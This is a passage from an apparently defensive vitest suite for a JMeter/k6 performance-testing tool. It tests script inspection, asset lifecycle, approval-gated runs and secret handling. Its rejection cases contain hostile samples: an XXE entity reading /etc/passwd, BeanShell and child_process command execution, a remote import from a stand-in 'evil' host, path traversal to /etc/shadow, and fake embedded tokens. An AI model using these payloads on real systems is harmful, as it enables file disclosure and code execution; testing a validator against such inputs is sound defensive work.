import { spawn } from 'node:child_process';
import { createHash } from 'node:crypto';
import { chmod, mkdir, mkdtemp, readdir, readFile, rm, stat, writeFile } from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';
import {
  PerformanceAssetExecutor,
  PerformanceAssetImporter,
  PerformanceAssetRegistry,
  inspectPerformanceScript,
  validateJmxXmlSyntax,
  validateK6ScriptSyntax,
} from '@ape/integrations';
import { ApeMcpServer, type JsonRpcNotification } from '@ape/mcp';
import { DEFAULT_SECURITY_POLICY, LocalSecretProvider, PolicyEngine } from '@ape/policy';
import { NaturalLanguageIntentParser, createApeRuntime } from '@ape/runtime';
import {
  ApeError,
  CURRENT_SCHEMA_VERSION,
  OneUserReplayReportSchema,
  PolicyViolationError,
  ensureApeWorkspace,
  type AssetRunRecord,
} from '@ape/shared';
import { runCli } from '../../apps/cli/src/cli-runner.js';

const REPO_ROOT = path.resolve(fileURLToPath(new URL('../..', import.meta.url)));

function sha256(content: string): string {
  return createHash('sha256').update(content).digest('hex');
}

function makeCliCapture(cwd: string) {
  let stdout = '';
  let stderr = '';
  return {
    io: {
      cwd,
      writeOut: (t: string) => {
        stdout += t;
      },
      writeErr: (t: string) => {
        stderr += t;
      },
    },
    getStdout: () => stdout,
    getStderr: () => stderr,
  };
}

const VALID_JMX_SCRIPT = `<?xml version="1.0" encoding="UTF-8"?>
<jmeterTestPlan version="1.2" properties="5.0" jmeter="5.6.3">
  <hashTree>
    <TestPlan testname="Customer Payment Plan" enabled="true"/>
    <hashTree>
      <ThreadGroup testname="Main Thread Group" enabled="true">
        <stringProp name="ThreadGroup.num_threads">\${__P(ape.vu,1)}</stringProp>
        <stringProp name="ThreadGroup.ramp_time">\${__P(ape.rampUpSeconds,1)}</stringProp>
      </ThreadGroup>
      <hashTree>
        <CSVDataSet testname="Users CSV" enabled="true">
          <stringProp name="filename">data/users.csv</stringProp>
        </CSVDataSet>
        <hashTree/>
        <HTTPSamplerProxy testname="GET Catalog" enabled="true">
          <stringProp name="HTTPSampler.protocol">https</stringProp>
          <stringProp name="HTTPSampler.domain">qa.example.com</stringProp>
          <stringProp name="HTTPSampler.port">443</stringProp>
          <stringProp name="HTTPSampler.path">/api/catalog</stringProp>
        </HTTPSamplerProxy>
        <hashTree/>
      </hashTree>
    </hashTree>
  </hashTree>
</jmeterTestPlan>
`;

const VALID_K6_SCRIPT = `import http from 'k6/http';
import { check, sleep } from 'k6';
import { SharedArray } from 'k6/data';

const users = new SharedArray('users', () => open('./data/users.csv').split('\\n'));

export const options = {
  vus: Number(__ENV.APE_VUS || 1),
  duration: __ENV.APE_DURATION || '5s',
};

export default function () {
  const res = http.get((__ENV.APE_BASE_URL || 'https://qa.example.com') + '/api/catalog');
  check(res, { 'status is 200': (r) => r.status === 200 });
  sleep(0.1);
}
`;

const SYNTHETIC_JTL_RESULT = [
  'timeStamp,elapsed,label,responseCode,responseMessage,threadName,dataType,success,failureMessage,bytes,sentBytes,grpThreads,allThreads,URL,Latency,IdleTime,Connect',
  '1766070000000,42,GET Catalog,200,OK,TG 1-1,text,true,,512,128,1,1,https://qa.example.com/api/catalog,38,0,5',
  '1766070000100,55,GET Catalog,200,OK,TG 1-1,text,true,,512,128,1,1,https://qa.example.com/api/catalog,50,0,4',
].join('\n');

const SYNTHETIC_K6_JSON_RESULT = [
  JSON.stringify({
    type: 'Point',
    metric: 'http_req_duration',
    data: {
      time: '2026-12-18T10:00:00.000Z',
      value: 34.5,
      tags: { name: 'GET /api/catalog', status: '200', method: 'GET' },
    },
  }),
  JSON.stringify({
    type: 'Point',
    metric: 'http_reqs',
    data: {
      time: '2026-12-18T10:00:00.000Z',
      value: 1,
      tags: { name: 'GET /api/catalog', status: '200', method: 'GET' },
    },
  }),
  JSON.stringify({
    type: 'Point',
    metric: 'http_req_failed',
    data: {
      time: '2026-12-18T10:00:00.000Z',
      value: 0,
      tags: { name: 'GET /api/catalog', status: '200', method: 'GET' },
    },
  }),
].join('\n');

function makePassingReplayReport(applicationId = 'shop-qa') {
  const now = new Date().toISOString();
  return OneUserReplayReportSchema.parse({
    schemaVersion: CURRENT_SCHEMA_VERSION,
    replayId: `rpl-${Date.now()}`,
    applicationId,
    journeyId: 'jrn-ws8a-unit',
    engine: 'jmeter',
    scriptPath: 'scripts/test.jmx',
    scriptSha256: sha256(VALID_JMX_SCRIPT),
    passed: true,
    authorizationVerified: true,
    authenticationPassed: true,
    correlationValidationPassed: true,
    stepOrderingValid: true,
    assertionsPassed: true,
    totalSteps: 1,
    passedSteps: 1,
    failedSteps: 0,
    durationMs: 42,
    executedAt: now,
    diagnostics: [],
    stepResults: [
      {
        stepId: 'step-01',
        label: 'GET Catalog',
        method: 'GET',
        url: 'http://127.0.0.1:8080/api/catalog',
        statusCode: 200,
        latencyMs: 42,
        success: true,
        assertionPassed: true,
        correlationValid: true,
      },
    ],
  });
}

async function writePermissiveWorkspacePolicy(
  workspaceRoot: string,
  allowedDomains: string[] = ['qa.example.com', '127.0.0.1', 'localhost'],
): Promise<void> {
  const policyPath = path.join(workspaceRoot, 'config', 'security-policy.json');
  await mkdir(path.dirname(policyPath), { recursive: true });
  await writeFile(
    policyPath,
    JSON.stringify(
      {
        ...DEFAULT_SECURITY_POLICY,
        allowedDomains,
        readOnlyByDefault: false,
      },
      null,
      2,
    ),
    'utf8',
  );
}

describe('P14 WS-8A: Script Import, Deep Static Validation, Lifecycle, MCP, Cursor & Runtime Parity', () => {
  let tmpDir: string;

  beforeEach(async () => {
    tmpDir = await mkdtemp(path.join(os.tmpdir(), 'ape-p14-ws8a-'));
    await ensureApeWorkspace(tmpDir);
    await writePermissiveWorkspacePolicy(tmpDir);
  });

  afterEach(async () => {
    await rm(tmpDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 });
  });

  // ============================================================================
  // 1. Script Import & Deep Static Validation (JMX & k6)
  // ============================================================================

  describe('1. Script Import & Deep Static Validation (JMX & k6)', () => {
    it('validates well-formed JMX XML via tag-stack parser, extracts targets, dependencies, and SHA-256', () => {
      const xmlCheck = validateJmxXmlSyntax(VALID_JMX_SCRIPT);
      expect(xmlCheck.valid).toBe(true);
      expect(xmlCheck.errors).toHaveLength(0);

      const report = inspectPerformanceScript('jmeter', VALID_JMX_SCRIPT, {
        isImported: true,
        policyEngine: new PolicyEngine({
          ...DEFAULT_SECURITY_POLICY,
          allowedDomains: ['127.0.0.1', 'localhost', 'qa.example.com'],
        }),
      });
      expect(report.passed).toBe(true);
      expect(report.syntaxValid).toBe(true);
      expect(report.syntaxErrors).toHaveLength(0);
      expect(report.sha256).toBe(sha256(VALID_JMX_SCRIPT));
      expect(report.discoveredTargetUrls.some((u) => u.includes('qa.example.com'))).toBe(true);
      expect(
        report.discoveredDependencies.some((d) => d.kind === 'csv' && d.path === 'data/users.csv'),
      ).toBe(true);
    });

    it('rejects malformed JMX XML (unclosed/mismatched tags or missing <TestPlan>) on inspection and import', async () => {
      const mismatchedJmx = `<?xml version="1.0" encoding="UTF-8"?>
<jmeterTestPlan version="1.2">
  <hashTree>
    <TestPlan testname="Broken"></ThreadGroup>
  </hashTree>
</jmeterTestPlan>`;

      const missingTestPlanJmx = `<?xml version="1.0" encoding="UTF-8"?>
<jmeterTestPlan version="1.2">
  <hashTree>
    <ThreadGroup testname="NoTestPlan"/>
  </hashTree>
</jmeterTestPlan>`;

      const mismatchedCheck = validateJmxXmlSyntax(mismatchedJmx);
      expect(mismatchedCheck.valid).toBe(false);
      expect(mismatchedCheck.errors.length).toBeGreaterThan(0);

      const missingTpCheck = validateJmxXmlSyntax(missingTestPlanJmx);
      expect(missingTpCheck.valid).toBe(false);
      expect(missingTpCheck.errors.some((e) => /TestPlan/i.test(e))).toBe(true);

      const registry = new PerformanceAssetRegistry(tmpDir);
      const importer = new PerformanceAssetImporter({ workspaceRoot: tmpDir, registry });
      const badFile = path.join(tmpDir, 'broken.jmx');
      await writeFile(badFile, mismatchedJmx, 'utf8');

      await expect(
        importer.importScriptFile({
          filePath: badFile,
          assetId: 'broken-jmx-asset',
          applicationId: 'shop-qa',
          name: 'Broken JMX',
          version: '1.0.0',
          environments: {
            qa: { baseUrl: 'http://127.0.0.1:8080', allowedDomains: ['127.0.0.1', 'localhost'] },
          },
        }),
      ).rejects.toThrow();
    });

    it('rejects JMX XXE (<!ENTITY>), OSProcessSampler/SystemSampler, and BeanShellSampler as critical', () => {
      const xxeJmx = `<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<jmeterTestPlan><hashTree><TestPlan testname="&xxe;"/></hashTree></jmeterTestPlan>`;
      const xxeReport = inspectPerformanceScript('jmeter', xxeJmx);
      expect(xxeReport.passed).toBe(false);
      expect(xxeReport.riskLevel).toBe('critical');
      expect(xxeReport.issues.some((f) => f.severity === 'error')).toBe(true);

      const osSamplerJmx = `<?xml version="1.0"?>
<jmeterTestPlan><hashTree><TestPlan testname="Evil"/><hashTree>
  <SystemSampler testname="Run Shell"/>
  <OSProcessSampler testname="Run OS"/>
</hashTree></hashTree></jmeterTestPlan>`;
      const osReport = inspectPerformanceScript('jmeter', osSamplerJmx);
      expect(osReport.passed).toBe(false);
      expect(osReport.riskLevel).toBe('critical');
      expect(osReport.issues.some((f) => f.severity === 'error')).toBe(true);

      const beanShellJmx = `<?xml version="1.0"?>
<jmeterTestPlan><hashTree><TestPlan testname="BeanShell"/><hashTree>
  <BeanShellSampler testname="Exec">Runtime.getRuntime().exec("whoami")</BeanShellSampler>
</hashTree></hashTree></jmeterTestPlan>`;
      const bsReport = inspectPerformanceScript('jmeter', beanShellJmx);
      expect(bsReport.passed).toBe(false);
      expect(bsReport.riskLevel).toBe('critical');
      expect(bsReport.issues.some((f) => f.severity === 'error')).toBe(true);
    });

    it('validates k6 JS syntax without executing user code and rejects malformed JS', () => {
      const validCheck = validateK6ScriptSyntax(VALID_K6_SCRIPT);
      expect(validCheck.valid).toBe(true);
      expect(validCheck.errors).toHaveLength(0);

      // If user code were ever executed, this side-effecting payload would throw or mutate globalThis
      const malformedK6 = `import http from 'k6/http';
globalThis.__APE_SHOULD_NEVER_RUN = true;
export default function () {
  http.get('https://qa.example.com'
`;
      const badCheck = validateK6ScriptSyntax(malformedK6);
      expect(badCheck.valid).toBe(false);
      expect(badCheck.errors.length).toBeGreaterThan(0);
      expect((globalThis as Record<string, unknown>)['__APE_SHOULD_NEVER_RUN']).toBeUndefined();

      const report = inspectPerformanceScript('k6', malformedK6);
      expect(report.syntaxValid).toBe(false);
      expect(report.passed).toBe(false);
    });

    it('rejects k6 k6/x/exec, eval(, child_process, and remote HTTP imports as critical', () => {
      const payloads: ReadonlyArray<{ label: string; code: string }> = [
        {
          label: 'k6/x/exec',
          code: `import exec from 'k6/x/exec';\nexport default function () { exec.command('ls'); }\n`,
        },
        {
          label: 'eval(',
          code: `import http from 'k6/http';\nexport default function () { eval('1+1'); http.get('https://qa.example.com'); }\n`,
        },
        {
          label: 'child_process',
          code: `import cp from 'child_process';\nexport default function () { cp.execSync('id'); }\n`,
        },
        {
          label: 'remote HTTP import',
          code: `import evil from 'https://evil.example.net/payload.js';\nexport default function () { evil(); }\n`,
        },
      ];

      for (const item of payloads) {
        const report = inspectPerformanceScript('k6', item.code);
        expect(report.passed, `Expected ${item.label} to fail inspection`).toBe(false);
        expect(report.riskLevel, `Expected ${item.label} to produce critical riskLevel`).toBe(
          'critical',
        );
        expect(
          report.issues.some((f) => f.severity === 'error'),
          `Expected ${item.label} to produce an error issue`,
        ).toBe(true);
      }
    });

    it('detects and rejects embedded secrets in JMX and k6 and never persists them to disk', async () => {
      const secretJmx = VALID_JMX_SCRIPT.replace(
        '/api/catalog',
        '/api/catalog</stringProp><stringProp name="Header.value">Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c',
      );
      const secretK6 = `import http from 'k6/http';
export default function () {
  const apiKey = "sk-live-super-secret-token-9876543210abcdef";
  const password = "SuperSecretPassword123!";
  http.get('https://qa.example.com/api', { headers: { Authorization: 'Bearer ' + apiKey, 'X-Pass': password } });
}
`;
      const jmxReport = inspectPerformanceScript('jmeter', secretJmx);
      expect(jmxReport.passed).toBe(false);
      expect(jmxReport.riskLevel).toBe('critical');
      expect(jmxReport.issues.some((i) => i.severity === 'error')).toBe(true);

      const k6Report = inspectPerformanceScript('k6', secretK6);
      expect(k6Report.passed).toBe(false);
      expect(k6Report.riskLevel).toBe('critical');
      expect(k6Report.issues.some((i) => i.severity === 'error')).toBe(true);

      const registry = new PerformanceAssetRegistry(tmpDir);
      const importer = new PerformanceAssetImporter({ workspaceRoot: tmpDir, registry });
      const k6File = path.join(tmpDir, 'secret-leak.k6.js');
      await writeFile(k6File, secretK6, 'utf8');

      await expect(
        importer.importScriptFile({
          filePath: k6File,
          assetId: 'secret-leak-asset',
          applicationId: 'shop-qa',
          name: 'Secret Leak',
          version: '1.0.0',
          environments: {
            qa: { baseUrl: 'http://127.0.0.1:8080', allowedDomains: ['127.0.0.1', 'localhost'] },
          },
          registerBlockedOnFailure: true,
        }),
      ).rejects.toThrow();

      // Verify asset directory was NEVER created on disk
      const assetDir = path.join(tmpDir, 'performance-tests', 'shop-qa', 'secret-leak-asset');
      await expect(stat(assetDir)).rejects.toThrow();
    });

    it('discovers dependencies (CSVDataSet, IncludeController, open(), relative import) and rejects path traversal', () => {
      const jmxWithDeps = `<?xml version="1.0" encoding="UTF-8"?>
<jmeterTestPlan version="1.2">
  <hashTree>
    <TestPlan testname="Deps Plan"/>
    <hashTree>
      <CSVDataSet testname="Safe CSV"><stringProp name="filename">data/customers.csv</stringProp></CSVDataSet>
      <IncludeController testname="Subflow"><stringProp name="IncludeController.includepath">fragments/login.jmx</stringProp></IncludeController>
    </hashTree>
  </hashTree>
</jmeterTestPlan>`;
      const depReport = inspectPerformanceScript('jmeter', jmxWithDeps);
      expect(
        depReport.discoveredDependencies.some(
          (d) => d.kind === 'csv' && d.path === 'data/customers.csv',
        ),
      ).toBe(true);
      expect(
        depReport.discoveredDependencies.some(
          (d) => d.kind === 'include' && d.path === 'fragments/login.jmx',
        ),
      ).toBe(true);

      const k6WithRelImport = `import http from 'k6/http';
import { helper } from './helpers/auth.js';
const payload = open('./data/items.json');
export default function () { helper(payload); http.get('https://qa.example.com'); }
`;
      const k6DepReport = inspectPerformanceScript('k6', k6WithRelImport);
      expect(k6DepReport.discoveredDependencies.some((d) => d.path === './helpers/auth.js')).toBe(
        true,
      );
      expect(k6DepReport.discoveredDependencies.some((d) => d.path === './data/items.json')).toBe(
        true,
      );

      // Path traversal vectors
      const traversalPayloads = [
        `<CSVDataSet><stringProp name="filename">../secrets.csv</stringProp></CSVDataSet>`,
        `<CSVDataSet><stringProp name="filename">/etc/passwd</stringProp></CSVDataSet>`,
        `<CSVDataSet><stringProp name="filename">C:\\Windows\\win.ini</stringProp></CSVDataSet>`,
        `<IncludeController><stringProp name="IncludeController.includepath">file:///etc/shadow</stringProp></IncludeController>`,
      ];
      for (const snippet of traversalPayloads) {
        const jmx = `<?xml version="1.0"?><jmeterTestPlan><hashTree><TestPlan testname="Traversal"/><hashTree>${snippet}</hashTree></hashTree></jmeterTestPlan>`;
        const r = inspectPerformanceScript('jmeter', jmx);
        expect(r.passed, `Expected traversal snippet to fail: ${snippet}`).toBe(false);
        expect(r.riskLevel).toBe('critical');
        expect(r.issues.some((f) => f.severity === 'error')).toBe(true);
      }
    });

    it('detects external plugins (kg.apc.jmeter.*, com.blazemeter.*, JSR223Sampler, k6/x/*) and sets risk level & warnings', () => {
      const pluginJmx = `<?xml version="1.0" encoding="UTF-8"?>
<jmeterTestPlan version="1.2">
  <hashTree>
    <TestPlan testname="Plugin Plan"/>
    <hashTree>
      <kg.apc.jmeter.threads.UltimateThreadGroup testname="UTG"/>
      <com.blazemeter.jmeter.threads.concurrency.ConcurrencyThreadGroup testname="CTG"/>
      <JSR223Sampler testname="Groovy Step"><stringProp name="script">log.info('ok')</stringProp></JSR223Sampler>
    </hashTree>
  </hashTree>
</jmeterTestPlan>`;
      const jmxPluginReport = inspectPerformanceScript('jmeter', pluginJmx, { isImported: true });
      expect(jmxPluginReport.detectedPlugins.length).toBeGreaterThanOrEqual(2);
      expect(['high', 'critical']).toContain(jmxPluginReport.riskLevel);
      expect(jmxPluginReport.riskReasons.length).toBeGreaterThan(0);

      const xk6Script = `import http from 'k6/http';
import sql from 'k6/x/sql';
export default function () { sql.open('sqlite3', ':memory:'); http.get('https://qa.example.com'); }
`;
      const k6PluginReport = inspectPerformanceScript('k6', xk6Script, { isImported: true });
      expect(k6PluginReport.detectedPlugins.some((p) => p.includes('k6/x/sql'))).toBe(true);
      expect(['high', 'critical']).toContain(k6PluginReport.riskLevel);
    });

    it('enforces PolicyEngine SSRF/allowlist strictly without hostname self-allowlisting bypass', async () => {
      const strictPolicy = new PolicyEngine({
        ...DEFAULT_SECURITY_POLICY,
        allowedDomains: ['127.0.0.1', 'localhost', 'qa.example.com'],
        readOnlyByDefault: false,
      });
      const registry = new PerformanceAssetRegistry(tmpDir);

      // Register an asset pointing to an UNAUTHORIZED domain (evil-target.internal)
      await registry.registerAsset({
        assetId: 'ssrf-check-asset',
        applicationId: 'shop-qa',
        name: 'SSRF Check Asset',
        version: '1.0.0',
        origin: 'ape-generated',
        source: 'compiled',
        description: 'P14 test performance asset',
        status: 'ACTIVE',
        defaultEnvironment: 'evil',
        environments: {
          evil: {
            baseUrl: 'https://evil-target.internal/api',
            allowedDomains: ['evil-target.internal'],
          },
        },
        scripts: [{ engine: 'jmeter', content: VALID_JMX_SCRIPT }],
      });

      const executor = new PerformanceAssetExecutor({
        workspaceRoot: tmpDir,
        policyEngine: strictPolicy,
        secretProvider: new LocalSecretProvider(tmpDir),
        assetRegistry: registry,
        customEngineRunner: async () => ({
          engineVersion: 'Apache JMeter 5.6.3 (mock)',
          resultsContent: SYNTHETIC_JTL_RESULT,
          engineLogContent: 'ok',
        }),
      });

      await expect(
        executor.executeAsset({
          assetId: 'ssrf-check-asset',
          engine: 'jmeter',
          profile: 'smoke',
          environment: 'evil',
        }),
      ).rejects.toThrow(PolicyViolationError);
    });
  });

  // ============================================================================
  // 2. 7-State Lifecycle, Versioning, Rollback & Immutability
  // ============================================================================

  describe('2. 7-State Lifecycle, Versioning, Rollback & Immutability', () => {
    it('registers imported script in IMPORTED status, blocks execution until approveImport, and supports versioning, compare, rollback & index rebuild', async () => {
      const policy = new PolicyEngine({
        ...DEFAULT_SECURITY_POLICY,
        allowedDomains: ['127.0.0.1', 'localhost', 'qa.example.com'],
        readOnlyByDefault: false,
      });
      const registry = new PerformanceAssetRegistry(tmpDir);
      const importer = new PerformanceAssetImporter({
        workspaceRoot: tmpDir,
        registry,
        policyEngine: policy,
      });
      const executor = new PerformanceAssetExecutor({
        workspaceRoot: tmpDir,
        policyEngine: policy,
        secretProvider: new LocalSecretProvider(tmpDir),
        assetRegistry: registry,
        customEngineRunner: async () => ({
          engineVersion: 'Apache JMeter 5.6.3 (mock)',
          resultsContent: SYNTHETIC_JTL_RESULT,
          engineLogContent: 'JMeter completed',
        }),
      });

      const jmxFile = path.join(tmpDir, 'customer-payment.jmx');
      await writeFile(jmxFile, VALID_JMX_SCRIPT, 'utf8');

      // 1. Import registers in IMPORTED state with importApproved: false
      const imported = await importer.importScriptFile({
        filePath: jmxFile,
        assetId: 'customer-payment',
        applicationId: 'shop-qa',
        name: 'Customer Payment',
        version: '1.0.0',
        environments: {
          qa: { baseUrl: 'http://127.0.0.1:8080', allowedDomains: ['127.0.0.1', 'localhost'] },
        },
      });
      expect(imported.asset.manifest.lifecycleState).toBe('IMPORTED');
      expect(imported.asset.manifest.importMetadata?.importApproved).toBe(false);

      // 2. Execution MUST fail closed before import approval
      await expect(
        executor.executeAsset({
          assetId: 'customer-payment',
          engine: 'jmeter',
          profile: 'smoke',
          approve: true,
          approvedBy: 'qa-lead',
        }),
      ).rejects.toThrow(PolicyViolationError);

      // 3. Explicit approveImport -> ACTIVE
      const approved = await importer.approveImport('customer-payment', '1.0.0', {
        approvedBy: 'security-reviewer',
        reason: 'Verified clean JMX',
        activate: true,
      });
      expect(approved.manifest.lifecycleState).toBe('ACTIVE');
      expect(approved.manifest.importMetadata?.importApproved).toBe(true);

      // 4. Register version 2.0.0 with modified script and different target URL
      const v2Jmx = VALID_JMX_SCRIPT.replace('/api/catalog', '/api/v2/catalog');
      await registry.registerAsset({
        assetId: 'customer-payment',
        applicationId: 'shop-qa',
        name: 'Customer Payment v2',
        version: '2.0.0',
        origin: 'ape-generated',
        source: 'compiled',
        description: 'P14 test performance asset',
        status: 'ACTIVE',
        defaultEnvironment: 'qa',
        environments: {
          qa: { baseUrl: 'https://qa.example.com/v2', allowedDomains: ['qa.example.com'] },
        },
        scripts: [{ engine: 'jmeter', content: v2Jmx }],
      });

      // 5. compareAssetVersions detects checksum & target diffs
      const comparison = await registry.compareAssetVersions('customer-payment', '1.0.0', '2.0.0');
      expect(comparison.manifestChecksumChanged).toBe(true);
      expect(comparison.differences.length).toBeGreaterThan(0);

      // 6. rollbackAssetVersion restores 1.0.0 without overwriting 2.0.0 immutable files
      const v2ScriptPath = path.join(
        tmpDir,
        'performance-tests',
        'shop-qa',
        'customer-payment',
        'versions',
        '2.0.0',
        'scripts',
        'customer-payment.jmx',
      );
      const v2ChecksumBefore = sha256(await readFile(v2ScriptPath, 'utf8'));

      const rolledBack = await registry.rollbackAssetVersion('customer-payment', '1.0.0');
      expect(rolledBack.manifest.version).toBe('1.0.0');
      expect(await registry.getActiveVersion('customer-payment')).toBe('1.0.0');

      const v2ChecksumAfter = sha256(await readFile(v2ScriptPath, 'utf8'));
      expect(v2ChecksumAfter).toBe(v2ChecksumBefore);

      // 7. rebuildIndexFromManifests reconstructs index after corruption/deletion
      const indexPath = registry.getIndexFilePath();
      await writeFile(indexPath, '{corrupted-json', 'utf8');
      const rebuilt = await registry.rebuildIndexFromManifests();
      expect(rebuilt.entries['customer-payment']).toBeDefined();

      await rm(indexPath, { force: true });
      const rebuiltAfterDelete = await registry.rebuildIndexFromManifests();
      expect(rebuiltAfterDelete.entries['customer-payment']).toBeDefined();
    });

    it('fails closed on execution for BLOCKED, DEPRECATED, and DRAFT assets', async () => {
      const policy = new PolicyEngine({
        ...DEFAULT_SECURITY_POLICY,
        allowedDomains: ['127.0.0.1', 'localhost', 'qa.example.com'],
        readOnlyByDefault: false,
      });
      const registry = new PerformanceAssetRegistry(tmpDir);
      const executor = new PerformanceAssetExecutor({
        workspaceRoot: tmpDir,
        policyEngine: policy,
        secretProvider: new LocalSecretProvider(tmpDir),
        assetRegistry: registry,
        customEngineRunner: async () => ({
          engineVersion: 'Apache JMeter 5.6.3 (mock)',
          resultsContent: SYNTHETIC_JTL_RESULT,
          engineLogContent: 'ok',
        }),
      });

      for (const lifecycle of ['DRAFT', 'DEPRECATED', 'BLOCKED'] as const) {
        const id = `asset-${lifecycle.toLowerCase()}`;
        await registry.registerAsset({
          assetId: id,
          applicationId: 'shop-qa',
          name: `Asset ${lifecycle}`,
          version: '1.0.0',
          origin: 'ape-generated',
          source: 'compiled',
          description: 'P14 test performance asset',
          status: lifecycle,
          defaultEnvironment: 'qa',
          environments: {
            qa: { baseUrl: 'http://127.0.0.1:8080', allowedDomains: ['127.0.0.1', 'localhost'] },
          },
          scripts: [{ engine: 'jmeter', content: VALID_JMX_SCRIPT }],
        });

        await expect(
          executor.executeAsset({ assetId: id, engine: 'jmeter', profile: 'smoke' }),
        ).rejects.toThrow(PolicyViolationError);
      }
    });
  });

  // ============================================================================
  // 3. Cancellation, Approval-Gated Pause/Resume, k6 Profile Execution & Secret Hygiene
  // ============================================================================

  describe('3. Cancellation, Approval-Gated Pause/Resume, k6 Profile Execution & Secret Hygiene', () => {
    it('persists awaiting_approval checkpoint on unapproved load run, resumes cleanly with approval, and writes all required artifacts', async () => {
      const policy = new PolicyEngine({
        ...DEFAULT_SECURITY_POLICY,
        allowedDomains: ['127.0.0.1', 'localhost', 'qa.example.com'],
        readOnlyByDefault: false,
      });
      const registry = new PerformanceAssetRegistry(tmpDir);
      await registry.registerAsset({
        assetId: 'checkout-flow',
        applicationId: 'shop-qa',
        name: 'Checkout Flow',
        version: '1.0.0',
        origin: 'ape-generated',
        source: 'compiled',
        description: 'P14 test performance asset',
        status: 'ACTIVE',
        defaultEnvironment: 'qa',
        environments: {
          qa: { baseUrl: 'http://127.0.0.1:8080', allowedDomains: ['127.0.0.1', 'localhost'] },
        },
        replayReport: makePassingReplayReport('shop-qa'),
        scripts: [{ engine: 'jmeter', content: VALID_JMX_SCRIPT }],
      });

      const mockRunner = async () => ({
        engineVersion: 'Apache JMeter 5.6.3 (mock)',
        resultsContent: SYNTHETIC_JTL_RESULT,
        engineLogContent: 'JMeter execution completed cleanly',
      });

      const executor = new PerformanceAssetExecutor({
        workspaceRoot: tmpDir,
        policyEngine: policy,
        secretProvider: new LocalSecretProvider(tmpDir),
        assetRegistry: registry,
        customEngineRunner: mockRunner,
      });

      // Unapproved load execution throws PolicyViolationError & persists awaiting_approval + checkpoint.json
      let blockedRunId = '';
      try {
        await executor.executeAsset({
          assetId: 'checkout-flow',
          engine: 'jmeter',
          profile: 'load',
          runtimeProperties: { 'ape.auth.token': 'TopSecretPauseToken_445566' },
        });
        expect.unreachable('Expected unapproved load run to throw PolicyViolationError');
      } catch (err) {
        expect(err).toBeInstanceOf(PolicyViolationError);
        const details = (err as PolicyViolationError).details as { runId?: string } | undefined;
        expect(details?.runId).toBeDefined();
        blockedRunId = details?.runId ?? '';
      }

      const awaitingRun = await executor.getRun(blockedRunId);
      expect(awaitingRun.status).toBe('awaiting_approval');

      const runDir = path.join(tmpDir, 'artifacts', 'runs', 'checkout-flow', blockedRunId);
      const checkpointText = await readFile(path.join(runDir, 'checkpoint.json'), 'utf8');
      expect(checkpointText).not.toContain('TopSecretPauseToken_445566');

      // Resume with explicit approval
      const resumed = await executor.resumeRun(blockedRunId, {
        approved: true,
        approvedBy: 'qa-lead',
        approvalReason: 'Approved for QA load window',
        customEngineRunner: mockRunner,
      });
      expect(resumed.run.status).toBe('completed');
      expect(resumed.run.approvalReference.approved).toBe(true);
      expect(resumed.run.approvalReference.approvedBy).toBe('qa-lead');

      // Verify all required run artifacts exist
      const requiredFiles = [
        'execution.json',
        'manifest-snapshot.json',
        'selected-profile.json',
        'execution-config.json',
        'engine.log',
        'results.jtl',
        'report/summary.json',
        'report/summary.md',
        'report/performance-analysis.json',
        'report/baseline-comparison.json',
        'checksums.json',
      ];
      for (const rel of requiredFiles) {
        const st = await stat(path.join(runDir, rel));
        expect(st.isFile(), `Missing artifact ${rel}`).toBe(true);
      }
    });

    it('cancels an awaiting_approval run and records cancelled status, timestamp, and actor', async () => {
      const policy = new PolicyEngine({
        ...DEFAULT_SECURITY_POLICY,
        allowedDomains: ['127.0.0.1', 'localhost', 'qa.example.com'],
        readOnlyByDefault: false,
      });
      const registry = new PerformanceAssetRegistry(tmpDir);
      await registry.registerAsset({
        assetId: 'cancel-target',
        applicationId: 'shop-qa',
        name: 'Cancel Target',
        version: '1.0.0',
        origin: 'ape-generated',
        source: 'compiled',
        description: 'P14 test performance asset',
        status: 'ACTIVE',
        defaultEnvironment: 'qa',
        environments: {
          qa: { baseUrl: 'http://127.0.0.1:8080', allowedDomains: ['127.0.0.1', 'localhost'] },
        },
        replayReport: makePassingReplayReport('shop-qa'),
        scripts: [{ engine: 'jmeter', content: VALID_JMX_SCRIPT }],
      });

      const executor = new PerformanceAssetExecutor({
        workspaceRoot: tmpDir,
        policyEngine: policy,
        secretProvider: new LocalSecretProvider(tmpDir),
        assetRegistry: registry,
      });

      let runId = '';
      try {
        await executor.executeAsset({
          assetId: 'cancel-target',
          engine: 'jmeter',
          profile: 'stress',
        });
      } catch (err) {
        runId = ((err as PolicyViolationError).details as { runId?: string })?.runId ?? '';
      }
      expect(runId).toBeTruthy();

      const cancelled = await executor.cancelRun(runId, {
        cancelledBy: 'qa-operator',
        reason: 'Maintenance window closed',
      });
      expect(cancelled.status).toBe('cancelled');
      expect(cancelled.cancelledAt).toBeDefined();
      expect(cancelled.cancelledBy).toBe('qa-operator');
    });

    it('executes k6 asset with customEngineRunner passing VUs/duration without mutating saved script, and fails closed when k6 binary is absent', async () => {
      const policy = new PolicyEngine({
        ...DEFAULT_SECURITY_POLICY,
        allowedDomains: ['127.0.0.1', 'localhost', 'qa.example.com'],
        readOnlyByDefault: false,
      });
      const registry = new PerformanceAssetRegistry(tmpDir);
      await registry.registerAsset({
        assetId: 'k6-catalog',
        applicationId: 'shop-qa',
        name: 'k6 Catalog Asset',
        version: '1.0.0',
        origin: 'ape-generated',
        source: 'compiled',
        description: 'P14 test performance asset',
        status: 'ACTIVE',
        defaultEnvironment: 'qa',
        environments: {
          qa: { baseUrl: 'http://127.0.0.1:8080', allowedDomains: ['127.0.0.1', 'localhost'] },
        },
        replayReport: makePassingReplayReport('shop-qa'),
        scripts: [{ engine: 'k6', content: VALID_K6_SCRIPT }],
      });

      const scriptPath = path.join(
        tmpDir,
        'performance-tests',
        'shop-qa',
        'k6-catalog',
        'scripts',
        'k6-catalog.k6.js',
      );
      const beforeHash = sha256(await readFile(scriptPath, 'utf8'));

      let observedEnv: Readonly<Record<string, string>> = {};
      const executor = new PerformanceAssetExecutor({
        workspaceRoot: tmpDir,
        policyEngine: policy,
        secretProvider: new LocalSecretProvider(tmpDir),
